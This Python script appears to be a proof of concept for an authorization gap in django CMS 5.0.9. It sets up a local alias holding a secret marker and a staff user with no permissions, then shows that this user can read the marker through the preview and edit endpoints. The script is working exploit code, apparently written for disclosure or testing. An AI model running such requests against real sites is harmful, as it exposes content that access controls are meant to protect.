#!/usr/bin/env python3
"""django CMS 5.0.9: the authorization added to render_object_structure (#8692) was not added to the
sibling render_object_preview / render_object_edit endpoints. A staff user with no permissions at all
can read the content of any frontend-editable non-page object (here: a djangocms-alias AliasContent)."""
import http.cookiejar, re, secrets, sys, urllib.error, urllib.parse, urllib.request
from html.parser import HTMLParser

BASE = (sys.argv[1] if len(sys.argv) > 1 else "http://127.0.0.1:8000").rstrip("/")
ADMIN = BASE + "/en/admin"
PW = "Local-test-only-0001!"
TAG = secrets.token_hex(6)
MARKER = "PROOF-SECRET-" + TAG


def fail(msg):
    print("FAIL:", msg)
    sys.exit(1)


class NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, *a, **k):
        return None


class Client:
    def __init__(self):
        self.jar = http.cookiejar.CookieJar()
        self.op = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(self.jar), NoRedirect)

    def req(self, url, data=None):
        if data is not None:
            data = urllib.parse.urlencode(data, doseq=True).encode()
        r = urllib.request.Request(url, data=data, headers={"Referer": url})
        try:
            with self.op.open(r, timeout=60) as resp:
                return resp.status, resp.headers.get("Location", ""), resp.read().decode("utf-8", "replace")
        except urllib.error.HTTPError as e:
            return e.code, e.headers.get("Location", ""), e.read().decode("utf-8", "replace")

    def csrf(self):
        for c in self.jar:
            if c.name == "csrftoken":
                return c.value
        return ""

    def get_form(self, url):
        s, _, body = self.req(url)
        if s != 200:
            fail(f"GET {url} -> {s}")
        p = FormParser()
        p.feed(body)
        return p.fields, body

    def post(self, url, fields):
        fields = dict(fields)
        fields["csrfmiddlewaretoken"] = self.csrf()
        return self.req(url, fields)

    def login(self, user):
        self.req(ADMIN + "/login/")
        s, loc, _ = self.post(ADMIN + "/login/", {"username": user, "password": PW, "next": "/en/admin/"})
        if s != 302 or "login" in loc:
            fail(f"login as {user} failed ({s} {loc})")


class FormParser(HTMLParser):
    """Collects the fields of the admin change form (enough to resubmit it)."""
    def __init__(self):
        super().__init__()
        self.fields, self._select, self._ta = {}, None, None

    def handle_starttag(self, tag, a):
        a = dict(a)
        n = a.get("name")
        if tag == "input" and n and a.get("type") not in ("submit", "button", "file"):
            if a.get("type") in ("checkbox", "radio"):
                if "checked" in a:
                    self.fields.setdefault(n, []).append(a.get("value", "on"))
            else:
                self.fields[n] = [a.get("value", "")]
        elif tag == "select" and n:
            self._select = n
            self.fields.setdefault(n, [])
        elif tag == "option" and self._select and "selected" in a:
            self.fields[self._select].append(a.get("value", ""))
        elif tag == "textarea" and n:
            self._ta = n
            self.fields[n] = [""]

    def handle_endtag(self, tag):
        if tag == "select":
            self._select = None
        if tag == "textarea":
            self._ta = None

    def handle_data(self, d):
        if self._ta:
            self.fields[self._ta][0] += d


# ---------------- setup (superuser only creates test data) ----------------
admin = Client()
admin.login("siteadmin")

# 1. a category and an alias holding a secret note
s, loc, _ = admin.post(ADMIN + "/djangocms_alias/category/add/?language=en", {"name": "ProofCat " + TAG, "_continue": "1"})
m = re.search(r"/category/(\d+)/change", loc)
if not m:
    fail(f"category create failed {s} {loc}")
cat_id = m.group(1)
s, loc, _ = admin.post(ADMIN + "/djangocms_alias/alias/add/?language=en",
                       {"content__name": "Proof alias " + TAG, "category": cat_id, "site": "",
                        "content__language": "en", "initial-content__language": "en", "_save": "1"})
if s != 302:
    fail(f"alias create failed {s}")
# find the preview link of the new alias content (gives content-type id and AliasContent id)
_, _, body = admin.req(ADMIN + "/djangocms_alias/alias/?language=en&q=" + urllib.parse.quote(TAG))
links = re.findall(r"/en/admin/cms/placeholder/object/(\d+)/preview/(\d+)/", body)
if not links:
    _, _, body = admin.req(ADMIN + "/djangocms_alias/alias/?language=en")
    links = re.findall(r"/en/admin/cms/placeholder/object/(\d+)/preview/(\d+)/", body)
if not links:
    fail("could not find alias preview link")
ct_id, ac_id = max(links, key=lambda t: int(t[1]))
edit_url = f"{ADMIN}/cms/placeholder/object/{ct_id}/edit/{ac_id}/"
preview_url = f"{ADMIN}/cms/placeholder/object/{ct_id}/preview/{ac_id}/"
structure_url = f"{ADMIN}/cms/placeholder/object/{ct_id}/structure/{ac_id}/"
_, _, body = admin.req(structure_url)
phs = re.findall(r'cms-placeholder-(\d+)', body)
if not phs:
    _, _, body = admin.req(edit_url)
    phs = re.findall(r'cms-placeholder-(\d+)', body)
if not phs:
    fail("could not find placeholder of the alias")
ph_id = phs[0]
add_url = (f"{ADMIN}/cms/placeholder/add-plugin/?placeholder_id={ph_id}&plugin_type=NotePlugin"
           f"&plugin_language=en&plugin_position=1")
s, _, _ = admin.post(add_url, {"body": MARKER})
if s not in (200, 302):
    fail(f"adding the note failed {s}")
_, _, body = admin.req(preview_url)
if MARKER not in body:
    fail("setup check: superuser does not see the marker in the alias preview")

# 2. a staff user with no permissions at all
low = "proofstaff" + TAG
s, loc, _ = admin.post(ADMIN + "/auth/user/add/", {"username": low, "usable_password": "true",
                                                    "password1": PW, "password2": PW, "_continue": "1"})
m = re.search(r"/auth/user/(\d+)/change", loc)
if not m:
    fail(f"user create failed {s} {loc}")
change_url = f"{ADMIN}/auth/user/{m.group(1)}/change/"
fields, _ = admin.get_form(change_url)
fields.pop("csrfmiddlewaretoken", None)
fields["is_staff"] = ["on"]
fields["is_active"] = ["on"]
fields["user_permissions"] = []
fields["groups"] = []
fields.pop("is_superuser", None)
fields["_save"] = ["1"]
s, loc, _ = admin.post(change_url, fields)
if s != 302:
    fail(f"making the user staff failed {s}")

# ---------------- low-privileged user ----------------
u = Client()
u.login(low)
print(f"[setup] alias content id={ac_id} (content type {ct_id}) holds {MARKER!r}; user {low!r} is staff with no permissions")

# control: permission rules deny this user the alias (change list, structure endpoint)
s1, _, b1 = u.req(ADMIN + "/djangocms_alias/alias/")
s2, _, b2 = u.req(structure_url)
print(f"[control] alias admin changelist -> {s1}; structure endpoint (fixed in 5.0.9) -> {s2}")
if s1 not in (403, 302) or s2 != 404 or MARKER in b1 or MARKER in b2:
    fail("control did not hold: user can already read the alias through the guarded paths")

# gap: preview and edit endpoints render the alias content without any permission check
leaked = []
for name, url in (("preview", preview_url), ("edit", edit_url)):
    s, _, b = u.req(url)
    hit = MARKER in b
    print(f"[gap] {name} endpoint {url[len(BASE):]} -> {s}, marker present: {hit}")
    if s == 200 and hit:
        leaked.append(name)

# anonymous users are still kept out by admin_view
s, loc, b = Client().req(preview_url)
print(f"[info] anonymous preview -> {s}")

if leaked:
    print("PROOF: OK")
    sys.exit(0)
fail("marker not leaked")
